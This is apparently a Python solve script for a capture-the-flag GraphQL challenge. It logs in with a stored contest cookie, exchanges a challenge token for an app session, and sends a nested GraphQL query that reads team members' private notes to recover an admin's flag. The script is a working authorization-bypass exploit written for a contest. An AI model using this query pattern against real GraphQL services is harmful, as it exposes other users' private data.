#!/usr/bin/env python3
"""Reproduce the GraphQL authorization flaw for The Shape of a Query.

The contest portal cookie is read from the local CTF toolkit config and never
printed. No flag is hard-coded: it is extracted from the exposed admin note.
"""

import argparse
import html
import json
import re
from pathlib import Path
from typing import Any
from urllib.parse import urljoin

import requests


CONFIG_PATH = Path.home() / ".config/ctf_toolkit/config.json"
CONTEST_WORKSPACE = "/home/light/Workspace/CTF/POCTF_2026"
PORTAL_ORIGIN = "https://pointeroverflowctf.com"
CHALLENGE_SLUG = "shape-of-query"
APP_ORIGIN = f"https://{CHALLENGE_SLUG}.pointeroverflowctf.com"
FLAG_PATTERN = re.compile(r"POCTF\{[^{}\s]+\}")
TOKEN_BLOCK = re.compile(
    r'<div\b(?=[^>]*\bclass\s*=\s*["\'][^"\']*\btoken-block\b[^"\']*["\'])[^>]*>(.*?)</div>',
    re.IGNORECASE | re.DOTALL,
)
GRAPHQL_QUERY = """query {
  me {
    team {
      members { id username role privateNotes }
    }
  }
}"""


def extract_admin_flag(response: dict[str, Any]) -> str:
    """Return the POCTF flag exposed in an ADMIN member's privateNotes."""
    try:
        members = response["data"]["me"]["team"]["members"]
    except (KeyError, TypeError) as exc:
        raise ValueError("GraphQL response has no team members") from exc

    for member in members:
        if str(member.get("role", "")).upper() != "ADMIN":
            continue
        note = member.get("privateNotes") or ""
        match = FLAG_PATTERN.search(note)
        if match:
            return match.group(0)
    raise ValueError("admin flag was not present in the GraphQL response")


def load_contest_cookie(config_path: Path = CONFIG_PATH) -> str:
    """Read the contest cookie from the local toolkit config without logging it."""
    config = json.loads(config_path.read_text(encoding="utf-8"))
    try:
        cookie = config["auth"][CONTEST_WORKSPACE]["cookie"]
    except (KeyError, TypeError) as exc:
        raise RuntimeError(
            f"No contest cookie configured for {CONTEST_WORKSPACE}"
        ) from exc
    if not isinstance(cookie, str) or not cookie.strip():
        raise RuntimeError("Configured contest cookie is empty")
    return cookie


def _set_cookie_header(session: requests.Session, raw_cookie: str) -> None:
    for part in raw_cookie.split(";"):
        if "=" not in part:
            continue
        name, value = part.strip().split("=", 1)
        if name:
            session.cookies.set(name, value, domain=".pointeroverflowctf.com", path="/")


def solve(config_path: Path = CONFIG_PATH, timeout: float = 20.0) -> str:
    session = requests.Session()
    _set_cookie_header(session, load_contest_cookie(config_path))
    session.headers.update(
        {
            "User-Agent": "Mozilla/5.0",
            "Origin": PORTAL_ORIGIN,
            "Referer": f"{PORTAL_ORIGIN}/challenges/{CHALLENGE_SLUG}/",
        }
    )

    challenge_page = urljoin(PORTAL_ORIGIN, f"/challenges/{CHALLENGE_SLUG}/")
    portal_response = session.get(challenge_page, timeout=timeout)
    portal_response.raise_for_status()
    match = TOKEN_BLOCK.search(portal_response.text)
    if not match:
        raise RuntimeError("Contest portal did not provide a challenge token")
    token = html.unescape(re.sub(r"<[^>]+>", "", match.group(1))).strip()
    if not token:
        raise RuntimeError("Challenge token block was empty")

    exchange = session.post(
        f"{APP_ORIGIN}/session/exchange",
        json={"token": token},
        timeout=timeout,
    )
    exchange.raise_for_status()
    exchange_body = exchange.json()
    if exchange_body.get("ok") is False:
        raise RuntimeError("Challenge session exchange was rejected")

    # Both hosts use a cookie named `session`; the contest cookie shadows the
    # application session unless it is removed after the exchange.
    session.cookies.clear(
        domain=".pointeroverflowctf.com", path="/", name="session"
    )
    graphql = session.post(
        f"{APP_ORIGIN}/graphql",
        json={"query": GRAPHQL_QUERY},
        headers={"Origin": APP_ORIGIN, "Referer": APP_ORIGIN + "/"},
        timeout=timeout,
    )
    graphql.raise_for_status()
    body = graphql.json()
    if body.get("errors"):
        raise RuntimeError("GraphQL returned an error")
    return extract_admin_flag(body)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument(
        "--config",
        type=Path,
        default=CONFIG_PATH,
        help="CTF toolkit config path (defaults to ~/.config/ctf_toolkit/config.json)",
    )
    parser.add_argument("--timeout", type=float, default=20.0)
    args = parser.parse_args()
    print(solve(config_path=args.config, timeout=args.timeout))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
